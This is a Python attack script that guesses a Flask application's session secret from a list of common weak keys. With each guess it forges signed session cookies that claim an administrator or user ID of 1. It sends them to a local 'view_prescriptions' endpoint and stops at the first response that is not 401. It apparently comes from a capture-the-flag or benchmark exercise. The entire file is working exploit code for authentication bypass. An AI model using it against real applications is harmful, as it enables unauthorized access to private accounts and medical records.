import hashlib, requests, json
from flask.sessions import SecureCookieSessionInterface
from flask.json.tag import TaggedJSONSerializer
import itsdangerous

s = SecureCookieSessionInterface()
serializer = s.serializer

secrets = ['secret','dev','development','medguard','MedGuard','medguard_secret','changeme','secret_key','secretkey','SECRET_KEY','supersecret','flask','key','admin','password','xbow','test','app','mysecretkey','your-secret-key','ThisIsSecret','123456','s3cr3t','flask-secret','prescription','med','medguard-app','dev-key','prod','default','insecure','session','keyboardcat','notsecret','abc123','my-super-secret-key','verysecret']
payoffs = [{'_user_id':'1','_fresh':True},{'_user_id':'1'},{'user_id':1},{'userID':1},{'userID':'1'},{'username':'admin'},{'user':'admin'},{'logged_in':True,'user_id':1},{'id':1}]

url='http://127.0.0.1:5003/view_prescriptions'
hits=[]
for sec in secrets:
    signer_candidates=[]
    try:
        ser = itsdangerous.URLSafeTimedSerializer(sec, salt='cookie-session', serializer=serializer, signer_kwargs={'key_derivation':'hmac','digest_method':hashlib.sha1})
        signer_candidates.append(('timed',ser))
    except Exception as e:
        pass
    try:
        ser2 = itsdangerous.URLSafeSerializer(sec, salt='cookie-session', serializer=serializer, signer_kwargs={'key_derivation':'hmac','digest_method':hashlib.sha1})
        signer_candidates.append(('plain',ser2))
    except Exception:
        pass
    for kind,ser in signer_candidates:
        for p in payoffs:
            try:
                ck = ser.dumps(p)
            except Exception:
                continue
            try:
                r = requests.get(url, cookies={'session':ck}, timeout=5)
            except Exception as e:
                continue
            if r.status_code != 401:
                hits.append((sec,kind,p,r.status_code,len(r.text),ck,r.text[:200]))
                print('HIT', sec, kind, p, r.status_code, len(r.text))
                print(ck)
                print(r.text[:500])
                raise SystemExit(0)
print('no hits, tried', len(secrets))
